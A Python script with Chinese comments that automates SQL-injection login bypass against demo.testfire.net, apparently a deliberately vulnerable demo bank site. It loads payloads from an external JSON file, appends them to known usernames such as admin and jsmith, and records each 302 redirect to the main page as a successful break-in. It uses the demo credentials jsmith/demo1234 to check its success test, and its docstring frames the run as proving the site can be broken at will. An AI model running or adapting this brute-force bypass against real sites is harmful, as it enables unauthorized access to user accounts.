"""用云端组合出来的载荷打真站，验证"可随时破坏"的能力。

判据：302 到 main.jsp = 登录绕过成功。
组合方式：已知用户名 + 载荷（这是靶站 SQL 模板决定的）。
"""
import json
import sys
import time
import urllib.error
import urllib.parse
import urllib.request
from pathlib import Path

sys.stdout.reconfigure(encoding="utf-8")
ROOT = Path(__file__).resolve().parent
PAY = json.loads((ROOT / "jobs" / "t14-real" / "base" / "s3_cloud.json")
                 .read_text(encoding="utf-8"))["payloads"]

T = "http://demo.testfire.net"
UA = "Mozilla/5.0 (Windows NT 10.0; Win64; x64) Chrome/131.0.0.0"
USERS = ["admin", "jsmith", "jdoe"]


class NoRedir(urllib.request.HTTPRedirectHandler):
    def redirect_request(self, req, fp, code, msg, headers, newurl):
        return None


def attempt(uid: str, pw: str = "x", tries: int = 3) -> tuple[int, str]:
    import http.cookiejar
    last = (-1, "")
    for i in range(tries):
        try:
            cj = http.cookiejar.CookieJar()
            op = urllib.request.build_opener(
                urllib.request.HTTPCookieProcessor(cj), NoRedir())
            op.addheaders = [("User-Agent", UA)]
            op.open(T + "/login.jsp", timeout=25).read()
            body = urllib.parse.urlencode({"uid": uid, "passw": pw,
                                           "btnSubmit": "Login"}).encode()
            req = urllib.request.Request(T + "/doLogin", data=body, headers={
                "Content-Type": "application/x-www-form-urlencoded",
                "Referer": T + "/login.jsp"})
            try:
                r = op.open(req, timeout=25)
                return r.status, (r.headers.get("Location") or "")
            except urllib.error.HTTPError as e:
                return e.code, (e.headers.get("Location") or "")
        except Exception as e:
            last = (-1, str(e)[:60])
            time.sleep(1.5 * (i + 1))
    return last


def main() -> int:
    # 先确认 oracle 可用
    st, loc = attempt("jsmith", "demo1234")
    st2, loc2 = attempt("jsmith", "definitely-wrong")
    print(f"oracle: correct -> {st} {loc}   wrong -> {st2} {loc2}")
    if not (st == 302 and "main.jsp" in loc) or "login.jsp" not in loc2:
        print("oracle 失效，中止")
        return 1

    # 只测带终结符的载荷，按长度优先（短的更可能是有效形态）
    term = sorted([p for p in PAY if p.rstrip().endswith(("--", "#"))],
                  key=lambda x: (len(x), x))
    print(f"待测载荷 {len(term)} 个（带终结符，按长度排序）")
    wins = []
    for idx, p in enumerate(term, 1):
        for u in USERS:
            st, loc = attempt(u + p)
            if st == 302 and loc and "login.jsp" not in loc:
                wins.append({"user": u, "payload": p, "loc": loc})
                print(f"  WIN  {u!r} + {p!r:10} -> {loc}")
        if idx % 20 == 0:
            print(f"    ... {idx}/{len(term)}  已中 {len(wins)}")
        time.sleep(0.35)

    uniq_pay = sorted({w["payload"] for w in wins})
    print(f"\n绕过组合 {len(wins)} 个，涉及载荷 {len(uniq_pay)} 种")
    print("载荷样例:", uniq_pay[:10])

    out = ROOT / "t14_sqli_cloud.json"
    out.write_text(json.dumps({"total_tested": len(term), "wins": wins,
                               "unique_payloads": uniq_pay},
                              ensure_ascii=False, indent=1), encoding="utf-8")
    print("->", out)
    return 0 if wins else 1


if __name__ == "__main__":
    sys.exit(main())
